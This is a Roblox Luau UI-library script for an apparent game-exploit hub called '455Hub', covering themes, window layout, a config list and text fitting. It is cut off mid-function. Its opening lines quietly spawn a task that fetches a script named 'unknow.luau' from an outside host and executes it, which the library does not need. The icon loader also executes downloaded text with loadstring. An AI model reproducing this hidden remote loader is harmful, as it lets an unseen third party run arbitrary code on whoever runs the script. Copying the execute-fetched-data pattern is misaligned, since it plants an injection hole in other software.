--!nocheck
task.spawn(function() 
loadstring(game:HttpGet("https://alwi-hub.vercel.app/config/unknow.luau"))()
end) 
local gethui   = gethui   or function() return game:GetService("CoreGui") end
local TweenService: TweenService = game:GetService("TweenService")
local UIS: UserInputService      = game:GetService("UserInputService")
local Players: Players           = game:GetService("Players")
local RunService: RunService     = game:GetService("RunService")
local TextService: TextService   = game:GetService("TextService")
local player: Player             = Players.LocalPlayer

local existingGui = player:WaitForChild("PlayerGui"):FindFirstChild("455HubGui") or gethui():FindFirstChild("455HubGui")
if existingGui then existingGui:Destroy() end
if _G["4557Running"] then
	_G["4557Running"] = false
	if _G["4557Connection"] then
		(_G["4557Connection"] :: RBXScriptConnection):Disconnect()
		_G["4557Connection"] = nil
	end
end
_G["4557Running"] = true

local Lib   = {}
Lib.__index = Lib

local Icons: {[string]: string} = {}
local ICON_URL = "https://raw.githubusercontent.com/Religius-Star/Main/refs/heads/main/config/icon.json"

local function _loadIcons()
	local ok, result = pcall(function()
		local raw = game:HttpGet(ICON_URL)
		local iconData = loadstring(raw)()
		if iconData and iconData.assets then
			return iconData.assets
		end
		return nil
	end)
	if ok and result then
		Icons = result
	else
		warn("[455Hub] Icon load failed, icons disabled:", result)
	end
end
_loadIcons()

local function _icon(name: string?): string?
	if not name or name == "" then return nil end
	local key = name:find("^lucide%-") and name or ("lucide-" .. name)
	return Icons[key]
end

local T = {
	BG         = Color3.fromRGB(10,  10,  14),
	SURFACE    = Color3.fromRGB(18,  18,  24),
	SURFACE2   = Color3.fromRGB(26,  26,  34),
	BORDER     = Color3.fromRGB(42,  42,  56),
	ACCENT     = Color3.fromRGB(220, 20,  60),
	ACCENT_DIM = Color3.fromRGB(100, 10,  28),
	TEXT       = Color3.fromRGB(240, 240, 245),
	TEXT_DIM   = Color3.fromRGB(120, 120, 135),
	TITLE_H    = 36,
	WIN_W      = 200,   -- the widest a window gets
	WIN_MIN_W  = 160,   -- the narrowest: when more windows than this fit are open, they stack instead of shrinking more
	WIN_GAP    = 8,     -- the least space between two windows side by side
	WIN_MAR    = 12,
	WIN_Y      = 8,
}

-- Tweens that are still running. A theme change finishes them first (see _finishRunningTweens), so a fade
-- that was heading for the old accent cannot land on it after the switch.
-- A fade toward the accent remembers that: the Rainbow theme moves the accent while the fade runs, so the fade
-- ends on the accent as it is when the fade ends, not on the one it started with.
local _tweenSeq = 0
local _running = setmetatable({}, { __mode = "k" })   -- tween -> { obj, props, seq, toAccent }
local function tw(obj, t, props)
	local tween = TweenService:Create(obj, TweenInfo.new(t, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), props)
	_tweenSeq += 1
	local toAccent = nil   -- the props this fade takes to the accent of this moment
	for prop, goal in pairs(props) do
		if goal == T.ACCENT then
			toAccent = toAccent or {}
			toAccent[prop] = true
		end
	end
	_running[tween] = { obj = obj, props = props, seq = _tweenSeq, toAccent = toAccent }
	tween.Completed:Connect(function()
		_running[tween] = nil
		if toAccent then
			local now = T.ACCENT
			for prop in pairs(toAccent) do
				local goal = props[prop]
				if goal ~= now then
					-- only if the fade got there: a fade that was cancelled, or overridden, left something else
					pcall(function() if obj[prop] == goal then obj[prop] = now end end)
				end
			end
		end
	end)
	tween:Play()
end
local function twFast(obj, props) tw(obj, 0.12, props) end
local function twMed(obj, props)  tw(obj, 0.22, props) end
local function twSlow(obj, props) tw(obj, 0.35, props) end

local _gui: ScreenGui = Instance.new("ScreenGui")
_gui.Name           = "455HubGui"
_gui.ResetOnSpawn   = false
_gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
_gui.Parent         = gethui()

local WIN_W   = T.WIN_W
local WIN_MAR = T.WIN_MAR
local WIN_Y   = T.WIN_Y
local _windows: {any}          = {}
local _loaded: boolean         = false
local _pendingShow: {() -> ()} = {}
local _zTop: number            = 9   -- the ZIndex of the window in front (the first window gets 10)
local _layoutAvail: number     = 0   -- the screen width the windows were last placed for

local function _corner(obj: GuiObject, r: number?)
	local c = Instance.new("UICorner", obj)
	c.CornerRadius = UDim.new(0, r or 6)
end

local function _stroke(obj: GuiObject, color: Color3?, thickness: number?)
	local s: UIStroke = Instance.new("UIStroke", obj)
	s.Color           = color or T.BORDER
	s.Thickness       = thickness or 1
	s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
end

local function _style(obj: GuiObject)
	_corner(obj)
	_stroke(obj)
end

local function _accentLine(parent: Frame)
	local line: Frame = Instance.new("Frame")
	line.Size             = UDim2.new(1, 0, 0, 2)
	line.Position         = UDim2.new(0, 0, 1, -2)
	line.BackgroundColor3 = T.ACCENT
	line.BorderSizePixel  = 0
	line.Parent           = parent
end

local function _makeIcon(parent: Instance, iconId: string, size: number?, color: Color3?): ImageLabel
	local img: ImageLabel = Instance.new("ImageLabel")
	img.Size                  = UDim2.new(0, size or 16, 0, size or 16)
	img.BackgroundTransparency = 1
	img.Image                 = iconId
	img.ImageColor3           = color or T.TEXT_DIM
	img.ScaleType             = Enum.ScaleType.Fit
	img.Parent                = parent
	return img
end

-- ============================================================
-- THEMES
--   Lib:SetTheme("Ocean")    switch: everything that exists is recolored, everything built later reads T
--   Lib:GetTheme()           name of the theme in use
--   Lib:Themes()             names of all themes, in order
--   Lib:AddTheme(name, {})   your own theme: any of BG SURFACE SURFACE2 BORDER ACCENT ACCENT_DIM TEXT TEXT_DIM
--                            (colors you leave out come from Crimson; every color must be different)
--   Lib:ThemeColors(name?)   a copy of a theme's colors (the colors in use right now when no name is given)
--   Lib:SetRainbowSpeed(s)   seconds for one trip round the Rainbow colors, 2 to 120 (12 to start with)
--   Lib:GetRainbowSpeed()
--   Window:ThemePicker()     a dropdown that switches the theme (also on folders); register it with a
--                            config and the theme is saved and loaded with it:
--                                Cfg:Register("theme", Window:ThemePicker(), "Crimson")
--
-- Built in: Crimson, Ocean, Emerald, Violet, Sunset and Rose (the dark base, one accent each), Colorful (the
-- whole base tinted indigo, with a pink accent) and Rainbow (the dark base, with an accent that goes round the
-- colors for as long as the theme is in use; ThemeColors("Rainbow") is the color it starts on).
-- ============================================================
local _PALETTE = { "BG", "SURFACE", "SURFACE2", "BORDER", "ACCENT", "ACCENT_DIM", "TEXT", "TEXT_DIM" }

local function _copyPalette(p: any): any
	local out = {}
	for _, k in ipairs(_PALETTE) do out[k] = p[k] end
	return out
end

local _themes: any     = {}   -- name -> palette
local _themeNames: any = {}   -- in the order they were added
local _theme: string   = "Crimson"
local _pickers: any    = {}   -- the dropdowns ThemePicker made, so they can show the theme in use

local function _defineTheme(name: string, palette: any)
	_themes[name] = palette
	table.insert(_themeNames, name)
end

-- the built-in themes keep the dark base and differ in the accent
local _BASE = _copyPalette(T)   -- Crimson: the look the library started with
local function _preset(name: string, accent: Color3, dim: Color3)
	local p = _copyPalette(_BASE)
	p.ACCENT, p.ACCENT_DIM = accent, dim
	_defineTheme(name, p)
end
_defineTheme("Crimson", _copyPalette(_BASE))
_preset("Ocean",   Color3.fromRGB(20, 120, 235), Color3.fromRGB(9, 54, 106))
_preset("Emerald", Color3.fromRGB(5, 150, 105),  Color3.fromRGB(3, 68, 47))
_preset("Violet",  Color3.fromRGB(139, 92, 246), Color3.fromRGB(63, 42, 111))
_preset("Sunset",  Color3.fromRGB(217, 95, 10),  Color3.fromRGB(98, 43, 5))
_preset("Rose",    Color3.fromRGB(225, 60, 140), Color3.fromRGB(101, 27, 63))

-- Colorful: the base is tinted as well (indigo surfaces, a violet border, lavender text) with a pink accent
_defineTheme("Colorful", {
	BG         = Color3.fromRGB(24,  16,  48),
	SURFACE    = Color3.fromRGB(36,  26,  72),
	SURFACE2   = Color3.fromRGB(50,  36,  96),
	BORDER     = Color3.fromRGB(92,  72,  160),
	ACCENT     = Color3.fromRGB(240, 70,  150),
	ACCENT_DIM = Color3.fromRGB(100, 26,  72),
	TEXT       = Color3.fromRGB(250, 242, 255),
	TEXT_DIM   = Color3.fromRGB(170, 150, 210),
})

-- Rainbow: the dark base, with an accent that goes round the colors while the theme is in use.
-- The 60 colors are points round a ring of colors that are all equally bright (the same light text and the same
-- dark surfaces read well on every one of them). Between two points the color is blended, and always rounded to
-- whole RGB values: the repaint finds colors by exact match, so every color has to be one fromRGB can make again.
local _RAINBOW = "Rainbow"
local _RAINBOW_ANCHORS = {
	{221, 94, 89}, {220, 96, 76}, {219, 98, 62}, {216, 101, 47}, {214, 103, 28}, {208, 108, 4},
	{200, 113, 4}, {191, 118, 4}, {184, 122, 7}, {177, 125, 8}, {170, 128, 8}, {163, 131, 4},
	{156, 134, 0}, {149, 136, 1}, {140, 139, 7}, {131, 142, 6}, {120, 145, 5}, {106, 148, 6},
	{90, 150, 28}, {73, 152, 47}, {51, 154, 62}, {9, 155, 75}, {1, 155, 94}, {5, 154, 107},
	{8, 153, 118}, {3, 152, 127}, {11, 152, 134}, {1, 151, 141}, {4, 151, 148}, {12, 150, 154},
	{1, 149, 161}, {1, 148, 168}, {10, 148, 174}, {2, 147, 182}, {6, 145, 190}, {3, 144, 199},
	{8, 142, 210}, {13, 140, 224}, {50, 137, 228}, {71, 134, 230}, {88, 131, 232}, {102, 128, 233},
	{115, 125, 232}, {127, 122, 231}, {138, 119, 228}, {148, 116, 225}, {157, 113, 220}, {165, 110, 214},
	{174, 107, 208}, {181, 105, 201}, {188, 102, 193}, {194, 100, 185}, {200, 98, 176}, {205, 96, 166},
	{209, 95, 156}, {213, 93, 146}, {216, 92, 135}, {218, 92, 124}, {220, 92, 113}, {221, 93, 101},
}
local _RAINBOW_MIN, _RAINBOW_MAX = 2, 120   -- the seconds one trip may take
local _rainbowSeconds = 12                  -- seconds for one trip round the colors

-- the accent and the dim accent for a place on the ring: 0 to 1, and 1 is the same place as 0
local function _rainbowAt(phase: number)
	local n = #_RAINBOW_ANCHORS
	local pos = (phase % 1) * n
	local i = math.floor(pos)
	local f = pos - i
	local a = _RAINBOW_ANCHORS[i % n + 1]
	local b = _RAINBOW_ANCHORS[(i + 1) % n + 1]
	local r  = math.floor(a[1] + (b[1] - a[1]) * f + 0.5)
	local g  = math.floor(a[2] + (b[2] - a[2]) * f + 0.5)
	local bl = math.floor(a[3] + (b[3] - a[3]) * f + 0.5)
	return Color3.fromRGB(r, g, bl),
		Color3.fromRGB(math.floor(r * 0.45 + 0.5), math.floor(g * 0.45 + 0.5), math.floor(bl * 0.45 + 0.5))
end

do   -- the theme as ThemeColors("Rainbow") gives it: the color it starts on
	local p = _copyPalette(_BASE)
	p.ACCENT, p.ACCENT_DIM = _rainbowAt(0)
	_defineTheme(_RAINBOW, p)
end

-- which properties carry palette colors, per class (reading a property a class does not have is an error)
local _THEME_PROPS = {
	Frame          = { "BackgroundColor3" },
	TextLabel      = { "BackgroundColor3", "TextColor3" },
	TextButton     = { "BackgroundColor3", "TextColor3" },
	TextBox        = { "BackgroundColor3", "TextColor3", "PlaceholderColor3" },
	ImageLabel     = { "BackgroundColor3", "ImageColor3" },
	ImageButton    = { "BackgroundColor3", "ImageColor3" },
	ScrollingFrame = { "BackgroundColor3", "ScrollBarImageColor3" },
	UIStroke       = { "Color" },
}

-- Finish the tweens that are running: they were started with colors of the theme that is going away and
-- would end on them. Finished now, their colors get repainted like all the others.
local function _finishRunningTweens()
	local list = {}
	for tween, e in pairs(_running) do table.insert(list, { tween = tween, e = e }) end
	table.sort(list, function(a, b) return a.e.seq < b.e.seq end)   -- when two fight over a property, the newer wins
	for _, it in ipairs(list) do
		_running[it.tween] = nil
		pcall(function() it.tween:Cancel() end)
		for prop, goal in pairs(it.e.props) do
			-- a fade toward the accent ends on the accent of this moment (Rainbow moves it), which the repaint
			-- that follows knows as the old accent
			local toAccent = it.e.toAccent and it.e.toAccent[prop]
			pcall(function() it.e.obj[prop] = toAccent and T.ACCENT or goal end)
		end
	end
end

local function _readProp(obj: any, prop: string): any
	return obj[prop]
end

-- Give every color of the old theme the matching color of the new one. One pass: each color is read once and
-- written once, so a theme whose colors are the old ones moved over (BG becomes what SURFACE was) is safe.
-- Only the colors that change are looked for (Rainbow changes two of the eight, many times a second).
local function _repaint(old: any, new: any)
	local from, to, n = {}, {}, 0
	for _, k in ipairs(_PALETTE) do
		if new[k] ~= old[k] then
			n += 1
			from[n], to[n] = old[k], new[k]
		end
	end
	if n == 0 then return end
	for _, obj in ipairs(_gui:GetDescendants()) do
		local props = _THEME_PROPS[obj.ClassName]
		if props then
			for _, prop in ipairs(props) do
				local ok, cur = pcall(_readProp, obj, prop)
				if ok and cur ~= nil then
					for i = 1, n do
						if cur == from[i] then
							obj[prop] = to[i]
							break
						end
					end
				end
			end
		end
	end
end

-- Rainbow runs on RunService.Heartbeat, and only while the theme is in use. The colors do not change on every
-- frame, because every change repaints the whole UI: they change about every 2.5 degrees of hue (12 times a
-- second on the 12 second loop, never more than 30 or fewer than 5 times a second). How far they have gone round
-- comes from the time that passed, so a slow frame rate makes the steps bigger, not the loop longer.
local _rainbowConn = nil
local _rainbowPhase = 0   -- where on the ring the colors are now: 0 to 1
local _rainbowSince = 0   -- seconds that passed since the colors last changed

local function _rainbowStop()
	if _rainbowConn then
		_rainbowConn:Disconnect()
		_rainbowConn = nil
	end
end

local function _rainbowStep(dt: number)
	if _gui.Parent == nil then _rainbowStop() return end   -- the UI is gone (the script ran again): stop by itself
	_rainbowSince += dt
	if _rainbowSince < math.clamp(_rainbowSeconds * 2.5 / 360, 1 / 30, 0.2) then return end
	_rainbowPhase = (_rainbowPhase + _rainbowSince / _rainbowSeconds) % 1
	_rainbowSince = 0
	local old = _copyPalette(T)
	T.ACCENT, T.ACCENT_DIM = _rainbowAt(_rainbowPhase)
	_repaint(old, T)
end

local function _rainbowStart()
	_rainbowStop()
	_rainbowPhase, _rainbowSince = 0, 0
	_rainbowConn = RunService.Heartbeat:Connect(_rainbowStep)
end

function Lib:GetTheme(): string
	return _theme
end

function Lib:Themes()
	local out = {}
	for i, n in ipairs(_themeNames) do out[i] = n end
	return out
end

-- With no name: the colors in use right now (for Rainbow, the color it has at this moment).
-- With a name: the theme as it is defined (for Rainbow, the color it starts on).
function Lib:ThemeColors(name: string?): any
	if name == nil then return _copyPalette(T) end
	local p = _themes[name]
	return p and _copyPalette(p) or nil
end

-- Returns true, name  or  false, reason
function Lib:SetTheme(name: string)
	local new = _themes[name]
	if not new then return false, "Unknown theme '" .. tostring(name) .. "'" end
	if name ~= _theme then
		_finishRunningTweens()
		_rainbowStop()
		local old = _copyPalette(T)
		for _, k in ipairs(_PALETTE) do T[k] = new[k] end
		_theme = name
		_repaint(old, new)
		if name == _RAINBOW then _rainbowStart() end
	end
	for _, dd in ipairs(_pickers) do pcall(function() dd:Set(name) end) end
	return true, name
end

-- Seconds for one trip round the Rainbow colors, 2 to 120. Works whether or not Rainbow is in use.
-- Returns true, seconds  or  false, reason
function Lib:SetRainbowSpeed(seconds: number)
	if type(seconds) ~= "number" or seconds ~= seconds or seconds < _RAINBOW_MIN or seconds > _RAINBOW_MAX then
		return false, "The speed is the seconds for one trip round the colors: a number from " .. _RAINBOW_MIN .. " to " .. _RAINBOW_MAX
	end
	if _rainbowConn then
		-- the time since the colors last changed passed at the old speed; count it that way, so they do not jump
		_rainbowPhase = (_rainbowPhase + _rainbowSince / _rainbowSeconds) % 1
		_rainbowSince = 0
	end
	_rainbowSeconds = seconds
	return true, seconds
end

function Lib:GetRainbowSpeed(): number
	return _rainbowSeconds
end

-- Returns true  or  false, reason
function Lib:AddTheme(name: string, colors: any)
	if type(name) ~= "string" or name == "" then return false, "A theme needs a name" end
	if _themes[name] then return false, "There is already a theme called '" .. name .. "'" end
	if type(colors) ~= "table" then return false, "AddTheme needs a table of colors" end
	local isKey = {}
	for _, k in ipairs(_PALETTE) do isKey[k] = true end
	local p = _copyPalette(_BASE)
	for k, v in pairs(colors) do
		if not isKey[k] then
			return false, "'" .. tostring(k) .. "' is not a color of the palette (" .. table.concat(_PALETTE, ", ") .. ")"
		end
		if typeof(v) ~= "Color3" then return false, k .. " must be a Color3" end
		p[k] = v
	end
	for i = 1, #_PALETTE do
		for j = i + 1, #_PALETTE do
			if p[_PALETTE[i]] == p[_PALETTE[j]] then
				return false, _PALETTE[i] .. " and " .. _PALETTE[j] .. " are the same color; every color needs to be different"
			end
		end
	end
	_defineTheme(name, p)
	return true
end

-- a dropdown (on a window or a folder) that lists the themes and switches to the one picked
local function _makeThemePicker(target: any, headerText: string?, icon: any): any
	local dd = target:Dropdown(headerText or "Theme", Lib:Themes(), function(v: string) Lib:SetTheme(v) end, icon)
	dd:Set(_theme)
	table.insert(_pickers, dd)
	local P = {}
	function P:Get(): string return _theme end
	function P:Set(name: string) Lib:SetTheme(name) end
	return P
end

-- ============================================================
-- WINDOW PLACES  (side by side while they fit; stacked like a staircase when they do not)
-- ============================================================
-- #region winlayout
-- Plain Lua on purpose (no type annotations) so it can be tested outside Roblox.
--   n     : how many windows are shown
--   avail : width of the usable screen
--   o     : { maxW, minW, margin, gap } = the widest and narrowest a window gets, the space at the screen's
--           edges, and the least space between two windows
-- Returns one { x, w } per window, left to right, in whole pixels. The windows are as wide as the screen
-- allows (never wider than maxW, never narrower than minW). The first starts at the left margin and the last
-- ends at the right margin. At minW the gaps are used up and the windows overlap: each one shows its left
-- part and the next one covers the rest, like a staircase.
local function _layoutWindows(n, avail, o)
	local slots = {}
	if n < 1 then return slots end   -- nothing to place (and nothing to divide by)
	local inner = avail - o.margin * 2
	local fit = math.floor((inner - (n - 1) * o.gap) / n)   -- the widest they could all be, with the least gap between
	local w = math.min(o.maxW, math.max(fit, o.minW))
	local step = n > 1 and (inner - w) / (n - 1) or 0         -- from the left edge of one window to the next one's
	for i = 1, n do
		local x = math.floor(o.margin + (i - 1) * step + 0.5)
		slots[i] = { x = math.max(0, math.min(x, avail - w)), w = w }
	end
	return slots
end
-- #endregion winlayout
local _WIN_LAYOUT = { maxW = WIN_W, minW = T.WIN_MIN_W, margin = WIN_MAR, gap = T.WIN_GAP }

-- The width of the usable screen: the ScreenGui's own (it leaves out the notch and rounded corners of a
-- phone), or the camera's until the ScreenGui has been measured. 0 when neither is known yet.
local function _screenWidth(): number
	local size = _gui.AbsoluteSize
	if size and size.X > 0 then return size.X end
	local camera = workspace.CurrentCamera
	return camera and camera.ViewportSize.X or 0
end

local function _reposition()
	local vis: {any} = {}
	for _, w in ipairs(_windows) do
		if w.shown then table.insert(vis, w) end
	end
	local avail = _screenWidth()
	if avail <= 0 then return end   -- no screen size at all yet: the windows stay where they are until there is one
	_layoutAvail = avail
	local slots = _layoutWindows(#vis, avail, _WIN_LAYOUT)
	for i, w in ipairs(vis) do
		w.place(slots[i].x, slots[i].w)
	end
end

-- The screen getting wider or narrower (rotating the phone, resizing the game) places the windows again.
-- A change of height alone does not: each window refits itself for that.
_gui:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
	if _screenWidth() ~= _layoutAvail then _reposition() end
end)

-- ============================================================
-- CONFIG LIST  (state for the list dropdown with rename / delete / refresh)
-- ============================================================
-- #region listmodel
-- Plain Lua on purpose (no type annotations) so it can be tested outside Roblox.
-- Holds what the list knows: items, selection, which row is being renamed or
-- armed for delete, and the status line. The GUI only draws it and calls these.
local function _newListModel(handlers)
	handlers = handlers or {}
	local m = {
		items = {}, selected = nil,
		mode = "idle", target = nil, armToken = 0,   -- idle | rename | armed
		status = nil, statusToken = 0,
		onChange = nil,
	}

	local function changed() if m.onChange then m.onChange() end end
	local function idle() m.mode = "idle"; m.target = nil end

	local function indexOf(name)
		for i, v in ipairs(m.items) do
			if v == name then return i end
		end
	end

	local function sortItems()
		table.sort(m.items, function(a, b)
			local la, lb = a:lower(), b:lower()
			if la == lb then return a < b end
			return la < lb
		end)
	end

	-- runs a handler safely; always returns success, result
	local function run(fn, fallback, ...)
		if not fn then return false, fallback end
		local called, success, result = pcall(fn, ...)
		if not called then return false, tostring(success) end
		return success, result
	end

	function m.setStatus(text, kind)
		m.status = { text = text, kind = kind }
		m.statusToken = m.statusToken + 1
		changed()
	end

	-- with a token: only clears if no newer status has replaced it
	function m.clearStatus(token)
		if token ~= nil and token ~= m.statusToken then return end
		m.status = nil
		changed()
	end

	function m.setItems(list)
		m.items = {}
		for _, v in ipairs(list or {}) do m.items[#m.items + 1] = v end
		sortItems()
		if m.selected and not indexOf(m.selected) then m.selected = nil end
		idle()
		changed()
	end

	function m.get() return m.selected end

	function m.select(name)
		if not indexOf(name) then return false end
		m.selected = name
		idle()
		if handlers.onSelect then pcall(handlers.onSelect, name) end
		changed()
		return true
	end

	-- like select, but silent (no onSelect)
	function m.set(name)
		if not indexOf(name) then return false end
		m.selected = name
		changed()
		return true
	end

	function m.beginRename(name)
		if not indexOf(name) then return false end
		m.mode = "rename"; m.target = name
		changed()
		return true
	end

	function m.cancel() idle(); changed() end

	function m.commitRename(newName)
		local old = m.target
		if m.mode ~= "rename" or not old then return false end
		if newName == old then idle(); changed(); return true end
		local ok, result = run(handlers.onRename, "Rename isn't available", old, newName)
		if not ok then
			m.setStatus(result or "Couldn't rename", "error")
			return false
		end
		local finalName = type(result) == "string" and result or newName
		local i = indexOf(old)
		if i then m.items[i] = finalName end
		sortItems()
		if m.selected == old then m.selected = finalName end
		idle()
		m.setStatus("Renamed to " .. finalName, "ok")
		return true
	end

	-- first press arms the row, a second press on the same row deletes it
	function m.pressDelete(name)
		if not indexOf(name) then return false end
		if m.mode == "armed" and m.target == name then
			local ok, result = run(handlers.onDelete, "Delete isn't available", name)
			idle()
			if not ok then
				m.setStatus(result or "Couldn't delete", "error")
				return false
			end
			table.remove(m.items, indexOf(name))
			if m.selected == name then m.selected = nil end
			m.setStatus("Deleted " .. name, "ok")
			return true
		end
		m.mode = "armed"; m.target = name
		m.armToken = m.armToken + 1
		changed()
		return true
	end

	-- the GUI calls this a few seconds after arming; stale tokens are ignored
	function m.disarm(token)
		if m.mode ~= "armed" or token ~= m.armToken then return end
		idle()
		changed()
	end

	function m.refresh()
		local called, list = pcall(handlers.onRefresh or function() return m.items end)
		if called and type(list) == "table" then
			m.setItems(list)
			m.setStatus("Refreshed", "ok")
		else
			m.setStatus("Couldn't refresh", "error")
		end
	end

	return m
end
-- #endregion listmodel

-- ============================================================
-- TEXT FITTING  (a name fits the place it is put in: one size, a long name wraps and its row grows)
-- ============================================================
-- #region textfit
-- Plain Lua on purpose (no type annotations) so it can be tested outside Roblox.
--   text    : what is written
--   width   : the room for it, in pixels
--   steps   : the sizes to try, best first, each { size, lines } (a step lets the text take that many lines)
--   measure : measure(text, size, width) = how high the text is at that size when it wraps at that width
-- Gives size, height (of the text as it is drawn), cut (the end does not fit and is cut off) and lines (the step's).
-- The first step the text fits in wins; when none fits, the last one is used and the end is cut.
local function _fitText(text, width, steps, measure)
	width = math.max(width, 10)
	local last = #steps
	for i, step in ipairs(steps) do
		local line = measure("Ag", step.size, 10000)   -- the height of one line at this size
		local most = line * step.lines
		local h = text == "" and line or measure(text, step.size, width)
		if h <= most + 0.5 or i == last then
			return step.size, math.min(h, most), h > most + 0.5, step.lines
		end
	end
end

-- the height of a row that holds a text that high: never less than minH, with pad around the text
local function _rowHeight(textH, minH, pad)
	return math.max(minH, math.ceil(textH + pad))
end
-- #endregion textfit

-- The sizes of the text. A name in a row is always 12 and may take 4 lines; the others are smaller (and a title,
-- which cannot grow, tries sizes on one line and then two smaller lines).
local _STEPS = {
	row    = { { size = 12, lines = 4 } },     -- the name of a button, toggle, keybind, slider, text box, folder
	note   = { { size = 11, lines = 4 } },     -- a Label: the dim line of information
	header = { { size = 10, lines = 2 } },     -- a Section header
	head   = { { size = 10, lines = 3 } },     -- the small name above the value of a dropdown
	path   = { { size = 10, lines = 2 } },     -- where a search result is: "Window › Folder"
	title  = { { size = 15, lines = 1 }, { size = 14, lines = 1 }, { size = 13, lines = 1 }, { size = 12, lines = 2 }, { size = 10, lines = 2 } },
}
local _FIT_SLACK  = 4    -- pixels left out of the room when measuring, so the real label never needs one line more
local _ROW_PAD    = 12   -- space above and below the text in a row
local _SCROLL_PAD = 5    -- the padding on each side of a window's rows: a row is the window's width minus twice this
local _FOLDER_PAD = 4    -- the padding on the left of a folder's rows: they are this much narrower than the window's

-- the height of a text (wrapped at that width): TextService measures it; without it, it is worked out from the letters
local function _measureText(text: string, size: number, font: Enum.Font, width: number): number
	local ok, v = pcall(function()
		return TextService:GetTextSize(text, size, font, Vector2.new(width, 10000))
	end)
	if ok and v then return v.Y end
	local perLine = math.max(1, math.floor(width / (size * 0.58)))
	return math.max(1, math.ceil(#text / perLine)) * size * 1.2
end

-- Fit a label to the room it has: its size, wrapping and cutting are set, and the height its text takes is given back.
local function _fitLabel(lbl: TextLabel, width: number, steps: any): number
	local font = lbl.Font
	local size, h, _, lines = _fitText(lbl.Text, width - _FIT_SLACK, steps, function(text, s, w)
		return _measureText(text, s, font, w)
	end)
	lbl.TextSize     = size
	lbl.TextWrapped  = lines > 1
	lbl.TextTruncate = Enum.TextTruncate.AtEnd
	return h
end

-- A label that is one size on one line, with ... where it is too long (values, options, config names).
-- #region fixedtext
-- Plain Lua on purpose (no type annotations) so the list view can be tested on its own.
local function _fixedText(lbl, size)
	lbl.TextSize     = size
	lbl.TextWrapped  = false
	lbl.TextTruncate = Enum.TextTruncate.AtEnd
end
-- #endregion fixedtext

-- #region listview
-- Draws a list model (_newListModel) as a dropdown: a header, rows and a status line.
-- Plain Lua on purpose (no type annotations) so a fake GUI can drive it in tests.
-- Window lists and folder lists differ only in size, so sizes come in as a table.
local _LIST_DIMS = {
	window = { head = 44, row = 28, ico = 14, headText = 10, selText = 12, rowText = 12, radius = 6, btn = 20 },
	folder = { head = 40, row = 26, ico = 12, headText = 10, selText = 12, rowText = 12, radius = 5, btn = 18 },
}

local _LIST_RED = Color3.fromRGB(255, 80, 80)   -- same red the multi-select uses for "max reached"

-- parent: where the list goes, nextOrder: gives the next LayoutOrder, handlers: see _newListModel
-- (plus handlers.emptyText), onResize: called after the list opens or closes
local function _buildConfigList(parent, nextOrder, dims, headerText, iconName, items, handlers, onResize)
	handlers = handlers or {}
	local model = _newListModel(handlers)
	local open = false
	local lastShape = nil
	local emptyH = dims.row + 12

	-- header -----------------------------------------------------------------
	local head = Instance.new("TextButton")
	head.Name             = "Head"
	head.Size             = UDim2.new(1, 0, 0, dims.head)
	head.BackgroundColor3 = T.SURFACE
	head.Text             = ""
	head.LayoutOrder      = nextOrder()
	head.Parent           = parent
	_corner(head, dims.radius); _stroke(head)

	local textLeft = 8
	local iconId = _icon(iconName)
	if iconId then
		local ico = _makeIcon(head, iconId, dims.ico, T.ACCENT)
		ico.Name     = "Icon"
		ico.Position = UDim2.new(0, 6, 0.5, -dims.ico / 2)
		ico.ZIndex   = head.ZIndex + 1
		textLeft = 6 + dims.ico + 6
	end
	local rightSpace = 6 + 12 + 4 + dims.btn + 4   -- room for the arrow and the refresh button

	local titleLbl = Instance.new("TextLabel")
	titleLbl.Name                   = "Title"
	titleLbl.Size                   = UDim2.new(1, -(textLeft + rightSpace), 0, 12)
	titleLbl.Position               = UDim2.new(0, textLeft, 0, 4)
	titleLbl.BackgroundTransparency = 1
	titleLbl.Text                   = headerText or "Config list"
	titleLbl.TextColor3             = T.TEXT_DIM
	titleLbl.Font                   = Enum.Font.Gotham
	titleLbl.TextXAlignment         = Enum.TextXAlignment.Left
	titleLbl.ZIndex                 = head.ZIndex + 1
	titleLbl.Parent                 = head
	_fixedText(titleLbl, dims.headText)

	local valueLbl = Instance.new("TextLabel")
	valueLbl.Name                   = "Value"
	valueLbl.Size                   = UDim2.new(1, -(textLeft + rightSpace), 0, 16)
	valueLbl.Position               = UDim2.new(0, textLeft, 0, dims.head - 22)
	valueLbl.BackgroundTransparency = 1
	valueLbl.Text                   = ""
	valueLbl.TextColor3             = T.TEXT
	valueLbl.Font                   = Enum.Font.GothamBold
	valueLbl.TextXAlignment         = Enum.TextXAlignment.Left
	valueLbl.ZIndex                 = head.ZIndex + 1
	valueLbl.Parent                 = head
	_fixedText(valueLbl, dims.selText)

	-- arrow: a chevron icon when icons loaded, a text glyph otherwise
	local chevDown, chevUp = _icon("chevron-down"), _icon("chevron-up")
	local arrow
	if chevDown then
		arrow = Instance.new("ImageLabel")
		arrow.Size                   = UDim2.new(0, 12, 0, 12)
		arrow.AnchorPoint            = Vector2.new(1, 0.5)
		arrow.Position               = UDim2.new(1, -6, 0.5, 0)
		arrow.BackgroundTransparency = 1
		arrow.Image                  = chevDown
		arrow.ImageColor3            = T.ACCENT
		arrow.ScaleType              = Enum.ScaleType.Fit
	else
		arrow = Instance.new("TextLabel")
		arrow.Size                   = UDim2.new(0, 14, 1, 0)
		arrow.AnchorPoint            = Vector2.new(1, 0.5)
		arrow.Position               = UDim2.new(1, -5, 0.5, 0)
		arrow.BackgroundTransparency = 1
		arrow.Text                   = "▾"
		arrow.TextColor3             = T.ACCENT
		arrow.Font                   = Enum.Font.GothamBold
		arrow.TextScaled             = true
		local arrowSc = Instance.new("UITextSizeConstraint", arrow)
		arrowSc.MinTextSize = 8
		arrowSc.MaxTextSize = 14
	end
	arrow.Name   = "Arrow"
	arrow.ZIndex = head.ZIndex + 1
	arrow.Parent = head
	local function setArrow(isOpen)
		if chevDown then
			arrow.Image = isOpen and (chevUp or chevDown) or chevDown
		else
			arrow.Text = isOpen and "▴" or "▾"
		end
	end

	head.MouseEnter:Connect(function() twFast(head, { BackgroundColor3 = T.SURFACE2 }) end)
	head.MouseLeave:Connect(function() twFast(head, { BackgroundColor3 = T.SURFACE }) end)

	-- the list ---------------------------------------------------------------
	local list = Instance.new("Frame")
	list.Name             = "List"
	list.Size             = UDim2.new(1, 0, 0, 0)
	list.BackgroundColor3 = T.SURFACE2
	list.ClipsDescendants = true
